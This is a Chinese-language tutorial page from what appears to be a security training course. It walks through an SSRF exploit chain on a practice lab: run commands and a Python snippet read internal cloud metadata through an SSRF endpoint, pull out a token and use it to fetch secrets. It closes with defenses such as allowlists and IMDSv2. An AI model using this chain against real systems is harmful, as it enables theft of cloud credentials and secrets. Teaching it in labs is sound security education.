---
slug: ssrf-cloud
order: 6
title: SSRF 云元数据链：从内网到临时凭证
minutes: 11
script: scripts/python/06_ssrf_cloud_chain.py
labs: ssrf-cloud
tags: SSRF, 云元数据, 链式利用
summary: 通过 SSRF 接口读取内部云元数据，提取临时令牌，再访问需要 Bearer 认证的密钥接口，理解内外部地址差异。
---

## 学习目标

- 理解服务端请求伪造（SSRF）如何跨越信任边界；
- 区分“攻击者访问的地址”和“服务端内部访问的地址”；
- 把两个请求串成利用链：元数据 → token → 密钥接口。

## 运行

```bash
python scripts/python/06_ssrf_cloud_chain.py
# 远程靶场时，内部地址通常是容器内的 127.0.0.1:8401：
python scripts/python/06_ssrf_cloud_chain.py --base-url https://target.starport.internal --internal-base http://127.0.0.1:8401
```

## 关键步骤

1. 请求 `/api/ssrf/fetch?url=http://127.0.0.1:8401/internal/cloud/meta`；
2. 从响应 `body` 中解析 `token`；
3. 带 `Authorization: Bearer <token>` 访问 `/internal/cloud/secrets`，得到 flag。

```python
fetch = session.get(f"{base}/api/ssrf/fetch", params={"url": meta_url}, timeout=args.timeout)
meta = json.loads(fetch.json().get("body", "{}"))
token = meta["token"]
secrets = session.get(f"{base}/internal/cloud/secrets", headers={"Authorization": f"Bearer {token}"}, timeout=args.timeout)
```

## 为什么需要 `--internal-base`

`--base-url` 是脚本这一侧访问靶场的入口；`--internal-base` 是靶场服务端在 SSRF 请求中访问的内网地址。容器部署时，即使 `--base-url` 是公网域名，`--internal-base` 仍通常是 `http://127.0.0.1:8401`。写利用链脚本时，分清这两个视角非常重要。

## 防御要点

- 对 URL 使用白名单并限制协议、端口与重定向；
- 禁止访问环回、链路本地、私网与云元数据地址；
- 云元数据服务启用 IMDSv2/令牌保护；
- 不要仅依赖“禁止 127.0.0.1”这种字符串黑名单。

## 对应关卡

- [ssrf-cloud](#/labs/ssrf-cloud)

## 练习

1. 给脚本增加异常处理，区分“SSRF 请求失败”和“响应不是 JSON”；
2. 修改 `--internal-base` 观察错误信息；
3. 阅读指南《SSRF 与 XXE》，补充重定向绕过与 DNS 重绑定的防御。
